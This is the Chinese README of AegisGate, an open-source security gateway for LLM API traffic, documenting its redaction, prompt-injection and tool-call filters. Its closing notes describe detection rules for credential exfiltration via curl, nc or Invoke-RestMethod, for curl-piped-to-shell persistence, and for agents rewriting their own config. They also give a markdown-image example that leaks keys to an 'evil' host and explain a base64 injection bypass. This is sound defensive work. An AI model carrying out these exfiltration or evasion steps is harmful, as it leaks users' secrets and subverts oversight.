# AegisGate

> **[English](README.md)** | **中文**

**开源 LLM API 安全网关** — 部署在 AI 应用/Agent 与上游 LLM 服务商之间，在请求和响应两侧执行安全策略。

## AegisGate 是什么？

AegisGate 是一个自托管的流水线式安全代理，专为保护 LLM API 流量设计。将应用的 `baseUrl` 指向网关，即可自动执行 PII 脱敏、提示词注入检测、危险命令拦截和输出净化，然后再转发到真实上游模型。

### 核心特性

- **提示词注入防护** — 多层检测：正则模式、可选语义复核（灰区门控：`AEGIS_ENABLE_SEMANTIC_MODULE` + `AEGIS_SEMANTIC_SERVICE_URL` + `AEGIS_SEMANTIC_GRAY_LOW/HIGH`）、Unicode/编码攻击检测、拼写混淆防御
- **PII / 密钥脱敏** — 50+ 模式类别，覆盖 API Key、Token、信用卡号、身份证号、加密货币钱包地址/助记词、医疗记录等。注意 `/v1/chat/completions`、`/v1/responses`、`/v1/messages` 三条结构化会话路由**默认只跑凭据类子集**，避免误报破坏提示词，详见 [§1.2 脱敏覆盖范围](#12-脱敏覆盖范围当前)
- **危险响应净化** — 自动遮挡高风险 LLM 输出（Shell 命令、SQL 注入载荷、HTTP 走私），可配置安全等级（low/medium/high）
- **OpenAI 兼容 + Anthropic Messages 接口** — 直接替换 `/v1/chat/completions`、`/v1/responses`、`/v1/messages` 及通用代理；兼容 OpenAI 兼容服务商与 Anthropic Messages 上游
- **Anthropic ↔ OpenAI 协议转换** — Token 级 `compat` 模式自动将 Anthropic `/v1/messages` 请求转为 OpenAI `/v1/responses` 格式，Claude Code / Anthropic SDK 无需改代码即可对接 OpenAI 兼容上游（GPT-5.4 等）
- **MCP 与 Agent SKILL 支持** — 通过 Model Context Protocol 集成 Cursor、Claude Code、Codex、Windsurf 等 AI 编程 Agent
- **Token 路由** — 通过单个网关路由请求到多个上游服务商，每个 Token 绑定独立的上游地址和白名单
- **Web 管理控制台** — 内置管理界面，支持运行态概览、配置管理、配置历史与回滚、Token 管理、Provider 管理、安全规则增删改查、密钥轮换、请求统计和审计检索
- **灵活部署** — Docker Compose 一键部署，支持 SQLite/Redis/PostgreSQL 存储后端，Caddy TLS 终结

> **快速开始：** stock `docker-compose.yml` 可在干净主机直接执行 `docker compose up -d --build`，默认使用 SQLite、不依赖 external network，也不会注入不可达的 Docker 上游；需要联调时选择 `docker-compose.integrations.<provider>.yml` 并只创建对应网络。网关运行在 18080 端口，管理界面登录页 `http://localhost:18080/__ui__/login`。关键约束：仅支持单进程；空的 `AEGIS_V2_TARGET_ALLOWLIST` 默认拒绝全部目标。

核心目标：

- 统一入口：把安全策略集中在网关层，而不是散落在各个 Agent/应用里。
- 降低泄露面：请求侧脱敏与输入清洗、响应侧风险检测与阻断。
- 可追踪：统一审计、风险标签、自动遮挡/分割危险内容。

## 文档导航

| 文档 | 内容 |
| --- | --- |
| [WEBUI-QUICKSTART.md](WEBUI-QUICKSTART.md) | 本地 Web 控制台：登录、CSRF/ETag 用法、概览、配置中心、配置历史、规则工作台、审计工作台、哪些配置需重启 |
| [WEBUI-API-CONTRACT.md](WEBUI-API-CONTRACT.md) | 控制台 API 契约：配置来源优先级、保存事务、Token 兼容层、审计事件、敏感字段矩阵 |
| [WEBUI-ROLE-EVALUATION.md](WEBUI-ROLE-EVALUATION.md) | 只读角色评估；完整 RBAC 尚未实现 |
| [UPSTREAM-QUICKSTART.md](UPSTREAM-QUICKSTART.md) | 上游接入速查：CLIProxyAPI / Sub2API / AIClient-2-API，端口路由与 Docker 服务映射 |
| [OTHER_TERMINAL_CLIENTS_USAGE.md](OTHER_TERMINAL_CLIENTS_USAGE.md) | Codex CLI、Cherry Studio、VS Code、Cursor、WSL2 接入 |
| [SKILL.md](SKILL.md) | 给 Agent 直接执行的安装与接入手册 |
| [config/README.md](config/README.md) | 挂载配置目录、热更新限制、`model_map.json`、`gw_tokens.json` |
| [CHANGELOG.md](CHANGELOG.md) | 变更历史与破坏性变更 |
| [ROADMAP.md](ROADMAP.md) | 尚未落地的架构级工作与已知取舍 |
| [SECURITY.md](SECURITY.md) | 支持版本与私下漏洞报告渠道 |
| [docs/deployment-capabilities.md](docs/deployment-capabilities.md) | 部署能力矩阵、发布追溯与安全配置清单 |
| [docs/release-checklist.md](docs/release-checklist.md) | 标签、产物、镜像、回滚与发布核验清单 |

## 上游接入

> 本节是速查版；三个已验证上游的完整接入步骤（含 Docker 服务名、网络连通性排查）见 [UPSTREAM-QUICKSTART.md](UPSTREAM-QUICKSTART.md)。

AegisGate 是独立的安全代理层，**不管理也不约束上游服务**。上游按各自官方文档独立安装运行，客户端请求时经网关即可。

### 已验证的上游


| 上游                                                               | 官方文档                                     | 默认端口 |
| ---------------------------------------------------------------- | ---------------------------------------- | ---- |
| [CLIProxyAPI](https://github.com/router-for-me/CLIProxyAPI)      | OAuth 多账号 LLM 代理（Claude/Gemini/OpenAI）   | 8317 |
| [Sub2API](https://github.com/Wei-Shaw/sub2api)                   | AI API 订阅管理平台（Claude/Gemini/Antigravity） | 8080 |
| [AIClient-2-API](https://github.com/justlovemaki/AIClient-2-API) | 多源 AI 客户端代理（Gemini CLI/Codex/Kiro/Grok）  | 3000 |
| 任意 OpenAI 兼容 API                                                 | —                                        | —    |


> 请先按上游官方文档完成安装和配置，确认上游本身可用后再接入网关。

### 四种接入场景

完整步骤（含 Docker 服务名、网络连通性排查、Caddy 要点）见 [UPSTREAM-QUICKSTART.md](UPSTREAM-QUICKSTART.md)。这里只留判断依据：

| 场景 | 适用条件 | 做法 |
| --- | --- | --- |
| **同机部署** | 网关与上游在同一台机器 | 客户端 Base URL 直接用 `/v1/__gw__/t/<端口号>`，无需注册 token。需 `AEGIS_ENABLE_LOCAL_PORT_ROUTING=true`；上游在 Docker 里时改用 `AEGIS_DOCKER_UPSTREAMS` 的服务名映射 |
| **远程上游** | 上游不在本机 | 端口路由不可用，用 `POST /__gw__/register` 注册 token 绑定远程地址，或直接编辑 `config/gw_tokens.json`（热重载，无需重启） |
| **公网暴露** | 需要域名 + TLS | 前置 Caddy 做 TLS 终结，见 [Caddyfile.example](Caddyfile.example)。`flush_interval -1` 必须设置，否则 SSE 会被缓冲 |
| **整域名转发** | 只想改域名，不想改 URL 路径 | 启动态 `AEGIS_ENABLE_GATEWAY_FORWARD=true`，在 `config/gw_forwards.json` 按 Host 配规则，客户端 Base URL 直接用网关域名，见 [§ 2.5](#25-整域名转发baseurl--网关域名) |

两条贯穿各场景的安全默认：

- 纯数字端口 token（1024–65535，如 `8317`）默认按**仅内网**处理。对公网暴露请注册随机 token（推荐）、启用请求 HMAC，或显式设置 `AEGIS_ALLOW_PUBLIC_NUMERIC_TOKENS=true`。
- `token__passthrough` 会禁用全部过滤器，同样默认**仅内网**；如需放开设 `AEGIS_ALLOW_PUBLIC_PASSTHROUGH_MODE=true`（危险）。

过滤模式后缀（`__redact` / `__passthrough`）见 [§ 2.3 过滤模式](#23-过滤模式token__redact--token__passthrough)；token 注册的完整参数见 [§ 2.1 Token 注册](#21-token-注册多上游多租户推荐)。

## Agent Skill

给 Agent 直接执行的安装与接入手册：

- [SKILL.md](SKILL.md)

## 1. 主要能力

- **MCP 与 SKILL 支持**：支持 MCP（Model Context Protocol）与 Agent SKILL 接入，可与 Cursor/Codex 等 Agent 环境配合使用；Agent 安装与接入手册见 [SKILL.md](SKILL.md)。
- OpenAI 兼容接口：
  - `POST /v1/chat/completions`
  - `POST /v1/responses`
  - `POST /v1/messages` — Anthropic Messages 专用端点（完整安全管道）；支持原样透传到 Anthropic 兼容上游，或通过 token `compat` 模式自动转换为 OpenAI Responses 格式
  - `POST /v1/files`、`POST /v1/images/edits`、`POST /v1/images/variations` — multipart 上传专用路由（注册在通用透传之前）：表单字段参与脱敏，体积上限走 `AEGIS_MAX_MULTIPART_BODY_BYTES`（60MB）而非 `AEGIS_MAX_REQUEST_BODY_BYTES`
  - `POST /v1/{subpath}` 通用透传路径；默认仍沿用 v1 请求/响应安全管道，只有 `__passthrough` 或命中 `AEGIS_UPSTREAM_WHITELIST_URL_LIST` 时才**整体旁路请求与响应双侧过滤管道（含 PII 脱敏）**
  - `POST /relay/generate` — 可选 Relay 兼容端点，默认关闭；需 `AEGIS_ENABLE_RELAY_ENDPOINT=true`
  - 若客户端把 `Responses API` 风格请求（仅 `input`）误发到 `/v1/chat/completions`，网关会转发到上游 `/v1/responses`，并把返回结果重新包装成 Chat Completions 的 JSON/SSE 形状
  - 若客户端把 `Chat Completions` 风格请求（`messages`）误发到 `/v1/responses`，网关会做反向兼容转换，并返回 Responses 风格结果
  - 对 `/v1/chat/completions`、`/v1/responses` 的 benign 或低风险响应，网关应保持原生协议/原生 schema，不因误触发而退化成整段 fallback；如需响应侧处理，也只在原结构内替换危险片段，并继续通过既有 `aegisgate` 元数据与审计链路做风险标记
  - 对直连 `/v1/messages` 的非流式响应，sanitize 后仍保持 Anthropic `type/message/content[]` 结构，不再退化成 `sanitized_text` 包装；风险标记继续走既有 `aegisgate` 元数据与审计链路
  - 对直连 `/v1/messages` 的流式响应，sanitize 后仍保持 Anthropic 原生 SSE 事件序列，只替换危险文本片段；风险标记继续通过既有 `aegisgate` 元数据与审计链路暴露，不会回退成 chat chunk 或 `[DONE]` 终止帧
- v2 通用 HTTP 代理（独立安全链路）：
  - 当前对外入口：`ANY /v2/__gw__/t/<token>/...`
  - 非 token `/v2` 路径会被安全边界拒绝
  - 必须携带 `x-target-url` 请求头指定原始目标地址，且目标主机必须命中 `AEGIS_V2_TARGET_ALLOWLIST`；留空时默认拒绝全部目标（fail-closed）
  - 请求侧：请求体脱敏（可开关，默认开）
  - 响应侧仅做 HTTP 注入攻击识别与危险片段替换（可开关，默认开）
    - 默认最小误拦模式：协议层高危特征（HTTP request smuggling / response splitting，如 CL.TE / TE.CL / TE.TE）
    - 可通过规则配置扩展检测模式
    - 对非流式文本/JSON 响应，命中后默认保留原响应状态码与结构，只替换危险片段，并通过 `x-aegis-v2-response-*` 响应头做风险标记
    - 对流式文本/SSE 响应，当前会在既有探测窗口内对命中片段做替换并继续透传；超过探测窗口的内容仍按原流式透传策略处理
- 通用透传代理（`POST /v1/{subpath}`）：
  - 涵盖 `/v1/messages/count_tokens` 等非 Chat/Responses/Messages 路径
  - `stream=true` 流式透传
  - 支持 query 透传（例如 `?anthropic-version=2023-06-01`）
  - 默认仍沿用 v1 请求/响应安全管道；若使用 `__passthrough` 或命中上游白名单绕过，才会跳过过滤
- 请求侧（`default.yaml` 的 `enabled_filters` 里启用的）：`exact_value_redaction`、`redaction`、`request_sanitizer`、`rag_poison_guard`；`_build_pipeline()` 另外构造了 `system_prompt_guard` 与 `untrusted_content_guard`，默认策略不启用它们，完整构造顺序见 §1.3
- 响应侧（默认策略）：`exact_value_redaction`、`anomaly_detector`、`injection_detector`、`rag_poison_guard`、`privilege_guard`、`tool_call_guard`、`restoration`、`post_restore_guard`、`output_sanitizer`
- 注意 `enabled_filters` 是**跨相位**名单：`anomaly_detector` / `injection_detector` / `privilege_guard` 只在响应相位构造，请求相位不跑
- 扩展脱敏：覆盖 `P0/P1` 常见敏感字段 + `Crypto` 专项字段（地址/私钥/助记词/交易所密钥）
- `responses` 结构化 `input` 预转发脱敏：覆盖 `user/developer/system/assistant` 与 `function_call_output/tool_output` 等节点
- 高风险自动处理：命中高风险时自动遮挡/分割危险片段后返回，无需人工确认
- 流式韧性：上游未发送 `[DONE]` 提前断流时，网关会合成恢复完成事件并补齐 `[DONE]`
- **语义复核（可选）**：当前主链路在**响应侧**支持语义复核：当 `AEGIS_ENABLE_SEMANTIC_MODULE=true` 且风险评分落在 `(AEGIS_SEMANTIC_GRAY_LOW, AEGIS_SEMANTIC_GRAY_HIGH)` 时，才会触发并调用 `AEGIS_SEMANTIC_SERVICE_URL` 指向的语义服务；未配置服务地址时，**仅灰区触发**会记录 `semantic_service_unconfigured` 并降级（不做语义风险抬升），不会自动切回仓库内 TF-IDF 路径。仓库仍保留 TF-IDF 模型资源与训练脚本，便于离线实验或后续接线。
- 可选能力：
  - 外部语义服务（超时、熔断、缓存）
  - HMAC + nonce 防重放
  - loopback-only 边界限制
- 存储后端：`sqlite` / `redis` / `postgres`

### 1.1 危险内容处理策略（当前行为）

> **重要变更**：yes/no 确认放行流程已移除。所有危险内容统一走自动处理，不再支持手动放行。

网关对 LLM 响应中的危险内容按以下分级自动处理：


| 风险等级          | 处理方式                                   | 示例                         |
| ------------- | -------------------------------------- | -------------------------- |
| **无风险**       | 直接透传                                   | 正常对话内容                     |
| **轻度危险**      | 每 3 字符插入 `-` 分割变形（chunked-hyphen）      | `dev-elo-per mes-sag-e`    |
| **重度危险/危险指令** | 危险片段替换为 `【AegisGate已处理危险疑似片段】`         | SQL 注入、反弹 shell、`rm -rf` 等 |
| **垃圾内容噪声**    | 替换为 `[AegisGate:spam-content-removed]` | 赌博/色情推广 + 伪造工具调用组合         |


处理后的内容会以 INFO 级别记录到网关日志（遮挡/分割后的安全摘要），便于审计追踪。

说明：

- `AEGIS_STRICT_COMMAND_BLOCK_ENABLED=true|false`（默认 `false`）：开启后命中强制命令规则即直接拦截并遮挡，不依赖 `security_level` 阈值。
- `AEGIS_CONFIRMATION_SHOW_HIT_PREVIEW=true|false`（默认 `true`）：拦截通知中是否展示命中片段（安全变形后）的预览。

### 1.2 脱敏覆盖范围（当前）

请求侧 `redaction` + `request_sanitizer` + `responses` 结构化 `input` 预转发脱敏 + 响应侧 `post_restore_guard` 已覆盖以下类别：

- 凭据/密钥：`API Key`、`Bearer`、`JWT`、`Cookie/Session`、`Private Key PEM`、`AWS Access/Secret`、`GitHub/Slack token`
- 金融标识：`银行卡`、`IBAN`、德国增值税号 `DE_VAT_ID`、`SWIFT/BIC`、`Routing/ABA`、银行账号字段
- 网络与设备：`IPv4/IPv6`、`MAC`、`IMEI/IMSI`、设备序列号
- 证件与合规：`SSN`、`税号`、德国 Steuernummer `DE_STEUERNR`、奥地利 SV-Nummer `AT_SV_NR`、`护照/驾照`、证书/执照编号、医疗记录号、医保受益人编号
- 人员与地理：姓名字段、地址/经纬度/邮编字段、精确日期（生日/入院/出院/死亡）、传真字段
- 车辆与生物：`VIN`、车牌字段、生物特征模板字段（文本形态）
- Crypto 专项：`BTC/ETH/SOL/TRON` 地址、`WIF/xprv/xpub`、助记词/seed phrase、交易所 API key/secret/passphrase
- 电脑/基础设施（仅带字段标签，即 `field: value` / `field=value` 格式）：主机名、系统用户名、OS 版本、内核信息、用户目录路径（`/home/`、`/Users/`、`C:\Users\`）、环境变量、容器 ID、K8s 资源名、内部服务 URL（`*.internal`、`*.local`、`*.svc.cluster.local`）

转发前覆盖的请求字段：chat `messages`、responses `input` 与 `instructions`、Anthropic `system`、
工具/函数定义（`tools` 与旧版 `functions`：`description`、`parameters` 默认值与枚举值）、multipart 表单字段，
以及通用 `/v1/<子路径>` 路由（embeddings、rerank 等）的完整 JSON body。
工具名、tool call 关联 id 与媒体定位符（`image_url` / `file_id`）始终原样转发，避免破坏上游调用。

具体启用哪些规则由路由决定，且打分流水线与转发路径使用同一判据（`is_low_false_positive_route`）：
`/v1/chat/completions`、`/v1/responses`、`/v1/messages` 的请求体是结构化会话内容，误报会破坏提示词，
因此只跑**低误报 id 集**（`redaction.relaxed_pii_ids`，默认仅凭据类 13 项）；其余 `/v1/` 路由（含通用代理）跑完整 59 项。
如需在这三条路由上也跑全量规则，可配置 `redaction.relaxed_pii_ids: ["*"]`。

完整口径是**六个执行面**而非两桶——打分那一遍和真正改写外发内容那一遍用的集合并不总是同一套：

| 执行面 | 范围 | 使用的集合 |
| --- | --- | --- |
| 管道层 · 对话路由 | `/v1/chat/completions`、`/v1/responses`、`/v1/messages` | relaxed（可配） |
| 管道层 · 其他路由 | 含 multipart、通用 JSON | 全量 |
| 转发层 · 对话消息 / `system` / `instructions` / 工具定义 | 同上三条路由 | relaxed（可配） |
| 转发层 · multipart 表单字段 | `/v1/files`、`/v1/images/*` | 全量 |
| 转发层 · 通用 `/v1/<子路径>` JSON | embeddings、rerank 等 | 全量 |
| v2 请求体 | `/v2/__gw__/t/<token>/...` | relaxed（可配，与对话路由同一套） |

两点需要在评估暴露面时特别注意：

- 每个执行面都**按路由**决定用哪套集合，打分与改写用同一条判据，因此两层不会分歧。此前转发层是按消息**角色**推导的，而所有真实角色都在"relaxed 角色集"里——等价于"永远 relaxed"，与路由无关。
- `field_value_patterns` 是**另一层**，三个执行层共用同一份编译器：显式 YAML 替换代码 fallback，不受 `relaxed_pii_ids` 增删影响。
- multipart 的**文件内容**在任何执行面上都不参与请求侧脱敏，只有同请求里的表单字段参与。

控制台会按规则逐条渲染这六个执行面（服务端计算后下发），见 [WEBUI-QUICKSTART.md](WEBUI-QUICKSTART.md) §4.3。

`responses` 结构化输入补充说明（当前）：

- 全节点文本扫描：`role=user/developer/system/assistant` + `type=function_call_output/tool_result/tool_output/computer_call_output`
- 角色分级：`user/developer/system/assistant/tool` 统一使用放宽规则（优先脱敏 token/key/secret/private key 等高风险项）
- 命中位置记录：日志记录 `path/field/role/pattern/count` 摘要（不含命中原文）
- 幂等：已包含 `[REDACTED:*]` 的文本不会重复脱敏

### 1.3 v1 / v2 实现链路与逻辑

统一入口（v1/v2 共用）：

1. `v1` 支持两种方式：默认上游直连（配置 `AEGIS_UPSTREAM_BASE_URL`）或 token 路径 `/v1/__gw__/t/<token>/...`
2. `v2` 必须走 token 路径：`/v2/__gw__/t/<token>/...`（避免非 token 的通用代理暴露）
3. token 路径会先被中间件重写到真实路由，并把 token 绑定信息注入请求上下文
4. 安全边界中间件执行基础限制：请求体大小限制、可选 loopback-only、可选 HMAC/nonce 防重放

`v1` 链路（OpenAI 兼容）：

1. 请求侧过滤：`exact_value_redaction -> redaction -> system_prompt_guard -> untrusted_content_guard -> request_sanitizer -> rag_poison_guard`
2. 转发到上游 LLM（chat/responses/generic 子路径）
3. 响应侧过滤：`exact_value_redaction -> anomaly_detector -> injection_detector -> rag_poison_guard -> privilege_guard -> tool_call_guard -> restoration -> post_restore_guard -> output_sanitizer`
4. 按风险处置：`allow / sanitize / block`（危险片段自动遮挡/分割，不走确认流程）
5. 记录审计事件（含风险标签、处置原因、确认状态）

说明：

- 上述顺序表示默认流水线构造顺序；实际是否执行仍取决于策略 `enabled_filters` 与全局开关。
- **`enabled_filters` 是跨相位名单**：同一个过滤器名字在请求相位和响应相位可能只在其中一边被构造。`anomaly_detector`、`injection_detector`、`privilege_guard` 虽然写在 `default.yaml` 的 `enabled_filters` 里，但 `pipeline_runtime._build_pipeline()` 只把它们挂在**响应相位**，请求相位没有它们的实例——名单里出现不等于两侧都跑。
- 请求相位要挂 `anomaly_detector`，前置条件是先把请求侧分数从响应门控共用的 `ctx.risk_score` 里隔离出来（独立字段，或封顶到 `OutputSanitizer` 的 sanitize 门以下）。共享分数会让一个干净回答被打上 `response_disposition=sanitize`、流式被掐断。`privilege_guard` 的请求相位需要先接上 `action_map`（请求侧现在是硬 `block`，不读阈值），否则声明「可执行 shell 命令」的编码 Agent 系统提示词会每次必被拦。两项都不在当前计划内，见 ROADMAP 单点待办。
- 当前默认策略包含 `tool_call_guard`，但 **不包含** `system_prompt_guard` 与 `untrusted_content_guard`：
  - 若需要对 `retrieval/web/tool/document` 等不可信来源做包裹与风险抬升，需在策略 YAML 中显式加入 `untrusted_content_guard`，并保持对应 feature flag 开启。
  - `tool_call_guard` 默认对未命中白名单的工具名和危险参数都按 `review` 处理（抬高风险分并标记复核，按阈值处置，而非无条件拦截）；文件写入类工具（`apply_patch`/`write`/`edit` 等约 12 个）仅跳过“路径引用类”规则（`sensitive_file_access`/`path_traversal`/`ssh_key_access`），仍执行执行类危险参数扫描，避免代码 diff 内容误触发路径类规则；`bash`/`shell` 等执行类工具名列入危险工具名单（命中即标记，默认动作 `review`，可配为 `block`），且仍走完整危险参数扫描。工具名白名单默认留空，避免误伤不同上游的自定义工具。若显式配置白名单，未命中的工具名默认按 `review` 处理。

`v2` 链路（通用 HTTP 代理）：

1. 读取 `x-target-url` 请求头获取原始目标 URL（必须是 `http://` 或 `https://` 完整 URL，含 query string）
2. 请求侧：仅做请求体脱敏（可选，默认开启），不做其他拦截
3. 转发到目标 HTTP(S) 地址（`follow_redirects=false`：不自动跟随 3xx 重定向，直接透传给客户端）
4. 响应侧：仅对响应正文做高危代码检测（HTTP 走私、响应拆分等嵌入式攻击特征）
5. 非流式文本/JSON 命中时：保留原响应状态码与 JSON/文本结构，只替换危险片段，并在响应头输出 `x-aegis-v2-response-sanitized`、`x-aegis-v2-response-rule-ids`
6. 流式文本/SSE 命中时：在当前探测窗口内替换危险片段并继续透传；正常 SSE 透传仍支持提前断流自动补 `[DONE]`

> **安全边界提示**：v2 代理默认启用 SSRF 防护（`AEGIS_V2_BLOCK_INTERNAL_TARGETS=true`），会阻止请求到内网 IP（RFC1918/loopback/link-local）和云元数据端点（169.254.169.254 等）。如需访问内网服务，可设为 `false` 并在网络层（防火墙、出口 ACL）做补偿控制。`AEGIS_V2_RESPONSE_FILTER_BYPASS_HOSTS` 仅用于跳过响应拦截，不是目标主机访问白名单。

### 1.4 过滤范围、安全检查、审计能力


| 维度       | v1                                                  | v2                                                                           |
| -------- | --------------------------------------------------- | ---------------------------------------------------------------------------- |
| 请求体过滤    | 脱敏 + 非可信来源隔离 + 请求清洗 + RAG 投毒检测                      | 仅脱敏（文本/JSON，可选）                                                              |
| 响应过滤     | 异常评分、注入检测、权限防护、恢复后防护、输出清洗                           | 仅正文高危代码检测与危险片段替换（HTTP smuggling/splitting 嵌入正文）                            |
| 可识别攻击/风险 | 系统提示词泄露、规则绕过、越权、编码混淆、危险 tool call 参数、投毒传播等          | 响应正文中嵌入的 HTTP smuggling/splitting 特征（CL.TE/TE.CL/TE.TE）；可扩展更多规则              |
| 处置动作     | `allow`、`sanitize`、`block`（自动遮挡/分割，无确认流程）           | `allow`、`sanitize`（非流式文本/JSON + 当前流式探测窗口） 、`block(403)`（其余显式阻断场景）        |
| 流式处理     | 支持（含流式窗口检测、提前断流恢复）                                  | 支持 SSE 透传（自动检测 `Accept: text/event-stream` 或 `"stream":true`；断流时补齐 `[DONE]`） |
| 审计       | 完整安全审计链路（`audit.jsonl` + 安全标签/处置记录 + 处理后内容 INFO 日志） | 运行日志与阻断元信息                                                                   |


### 1.5 命中后的处理方式（怎么处理）

1. `allow`：直接透传结果。
2. `sanitize`：过滤器就地替换敏感/可疑片段（如危险标签/URI/命令/垃圾内容）后直接返回。
3. `block`：高风险拦截，危险片段±20 字符上下文自动变形（轻度：chunked-hyphen 分割；重度：完全替换为网关提示）后返回。

> **注意**：yes/no 确认放行流程已永久移除。`AEGIS_REQUIRE_CONFIRMATION_ON_BLOCK` 设置已废弃，无论值为何均等同 `false`。

### 1.6 错误响应格式

当前实现**并不是所有路由都返回同一种 JSON 错误包裹**，分为三类。

第一类，token 解析类错误（扁平结构）：

```json
{
  "error": "token_not_found",
  "detail": "token invalid or expired"
}
```

第二类，管道内产生的错误（带 `request_id`）：

```json
{
  "error": {
    "message": "<人类可读原因>",
    "type": "aegisgate_error",
    "code": "<error_code>"
  },
  "error_code": "<error_code>",
  "detail": "<人类可读原因>",
  "request_id": "<request_id>",
  "aegisgate": { "...": "..." }
}
```

第三类，安全边界与管理接口的拒绝（`aegisgate/core/gateway_auth.py::_blocked_response`）。包裹形状与第二类相同，但**没有** `request_id`——请求还没进到分配 request_id 的那一层就被挡下了——且 `aegisgate` 块固定：

```json
{
  "error": {
    "message": "<人类可读原因>",
    "type": "aegisgate_error",
    "code": "<error_code>"
  },
  "error_code": "<error_code>",
  "detail": "<人类可读原因>",
  "aegisgate": { "action": "block", "risk_score": 1.0, "reasons": ["<error_code>"] }
}
```

调用方应优先以 HTTP 状态码以及稳定的错误码字段（`error`、`error.code`、`error_code`）为准，而不是假设所有端点都返回同一种固定 schema；特别是**不要把 `request_id` 当成必有字段**。

常见错误码：

| 错误码 | 含义 |
|--------|------|
| `token_not_found` | token 不存在、已删除，或持久化映射未恢复 |
| `token_route_required` | 非 token 的 `/v1` 或 `/v2` 请求被安全边界拒绝 |
| `invalid_filter_mode` | token URL 后缀中的过滤模式无法识别 |
| `gateway_key_invalid` | 管理接口传入的 `gateway_key` 不正确 |
| `missing_params` | 管理接口缺少必填 JSON 字段 |
| `request_body_too_large` | 请求体超过 `AEGIS_MAX_REQUEST_BODY_BYTES` 限制 |
| `missing_target_url_header` | v2 中复用于缺少 `x-target-url`、目标 URL 非法、或目标主机未进入 `AEGIS_V2_TARGET_ALLOWLIST` |
| `upstream_unreachable` | 网关无法连接上游 |
| `upstream_http_error` | 上游返回 4xx/5xx，网关透传了该失败 |

过滤管道命中后，成功响应里也可能附带 `aegisgate` 元数据对象，用于暴露风险评分、命中规则和处置信息。

### 1.7 自定义 HTTP 头

| Header | 方向 | 说明 |
|--------|------|------|
| `x-target-url` | 客户端 -> 网关 | v2 token 路径必填。必须是完整的 `http://` 或 `https://` URL，且主机名需已加入 `AEGIS_V2_TARGET_ALLOWLIST`。 |
| `x-aegis-request-id` | 网关 -> 上游 | 网关注入到上游请求中的追踪关联 ID。客户端无需设置，会出现在上游请求头和网关日志中。 |
| `x-aegis-filter-mode` | 网关内部 | 由 token URL 后缀（`__redact` / `__passthrough`）解析后重新注入。客户端自带该 Header 会被剥离。 |
| `x-aegis-redaction-whitelist` | 网关内部 | 由 token 绑定中的 `whitelist_key` 生成并注入。客户端自带该 Header 会被剥离或忽略。 |
| `x-aegis-proxy-token` | 反向代理 -> 网关 | 可选的「代理↔网关」互信凭据，取值为 `config/aegis_proxy_token.key`（首启自动生成，权限 `0600`）。校验通过时，非 token 的 `/v1/...` 与 `/v2/...` 请求**不再检查来源 IP 是否内网**，直接按 `AEGIS_UPSTREAM_BASE_URL` 转发——即它会解除下文 §2.0 的「仅内网」限制。该 key 等价于放行公网直连 `/v1` 的凭据，需与网关密钥同等保管与轮换，且绝不能下发给客户端。控制台轮换在写文件成功后对网关进程立即生效；Caddy 仍只在启动时读一次，因此 Caddy 转发的请求在 Caddy 重载前不会自动换成新 token。用法见 [Caddyfile.example](Caddyfile.example) 与 `scripts/caddy-entrypoint.sh`。 |

补充：

- `privilege_guard` 与 `request_sanitizer` 对研究/教学/引用类上下文有降权处理，避免安全分析类内容被过度拦截。
- **解码结果回流**：多级解码（base64 / hex / URL）出来的文本不再只匹配 `decoded_keywords` 那九条关键词，而是重跑 `direct_patterns` / `system_exfil_patterns` / `tool_call_injection_patterns` 三个指令族，命中记为 `decoded:<规则 ID>`，落进它作为明文时会落进的同一个信号桶。此前把一条注入用 base64 包一层，就能从刚刚扫过外层文本的每一个规则族旁边走过去。`html_markdown` / `remote_content` / `spam_noise` 这类描述**书写形式**的规则族刻意不回流——解码之后它们说明不了什么。
- `tool_call_guard` 若要切换到严格白名单模式，可在 `security_filters.yaml` 中显式配置 `tool_whitelist` 与 `action_map.tool_call_guard.disallowed_tool=block`。
- **外泄链路规则（`exfil_chain_*`）**：判定的是「采集 + 出口」两种能力在同一条命令里同时成立——凭据文件/凭据目录/浏览器密钥库/整环境导出，与 `curl -F`、`-T`、`--data-binary @`、管道进 `nc`、`Invoke-RestMethod -Method Post` 之类的外发动作。单独出现任意一侧都是日常开发动作，**不入库**；只有成对出现才判定。三条边界是刻意的：凭据文件必须带点前缀（`.env`，而不是 URL 里的 `/env` 路径段），`.env.example` 一类模板排除在外；`scp` / `rsync` 不在覆盖范围内——它们的 `-F`/`-T` 是「ssh config」「临时目录」而非「上传」；收割类规则要求出现真实的密钥关键字，而不只是一个看起来像递归的选项。分布在三处，各自的处置不同：
  - `tool_call_guard.dangerous_param_patterns`（6 条）：作用于工具调用参数，按 `review` 抬分并标记复核；同时经 `router::_tool_call_guard_patterns` 参与自动遮挡时的工具调用剥离。
  - `sanitizer.command_patterns`（5 条）：作用于响应正文，命中即 `response_disposition=sanitize`。少的那条是 `exfil_chain_secret_in_url_query`——正文里的一个文档示例 URL 不该让流式回答被截断。
  - `sanitizer.force_block_command_patterns`（2 条）：最高置信的两种形态，由 `AEGIS_STRICT_COMMAND_BLOCK_ENABLED`（默认 `false`）把关。
- **持久化规则（`exfil_persist_*`）**：判定「自启动面 + 拉取远程代码并执行」同时成立——`crontab` / `/etc/systemd/system` / LaunchAgents / `HKCU\...\Run` / `.bashrc` / `.zshrc` 等，配上 `curl … | sh`、`/dev/tcp/`、`Invoke-Expression` 之类的载荷。写 `.bashrc` 是日常配置、装个 cron 是日常部署，**单侧一律不判**；两者成对才没有善意解释。另有一条针对 agent 改写自身配置（MCP server 定义、`settings.json`、`CLAUDE.md`、skill 文件）后接网络命令的情形。这三条不在 `_PATH_REFERENCE_PATTERN_IDS` 里，因此对写文件类工具同样生效——攻击本身就是那次写入。
- **markdown 图片外带（`exfil_egress_markdown_image_secret`）**：`![](https://evil/?d=KEY)` 渲染即发出请求，不需要点击。规则**要求 query 里带密钥形态或 AegisGate 占位符**——不带密钥的普通 markdown 图片就只是一张图，既有的 `<img>` 规则也正是为此刻意不设动作。它同时登记在 `injection_detector.html_markdown_patterns`（只计分）与 `sanitizer.unsafe_markup_patterns`（真正移除）。后者是执行点：`OutputSanitizer` 是响应侧最后一个过滤器，跑在还原之后，看到的是占位符背后的真实凭据。
- **还原侧的位置判据**：`restoration.suspicious_context_patterns` 原本只问「措辞可不可疑」，不命中就无条件把占位符还原成真实值写回正文——措辞是可以改写的。新增三条**按位置**判定：占位符出现在 URL query 值、网络命令的参数位、markdown 图片 URL 里。这些位置正是数据离开本机的地方，换个说法绕不过去。
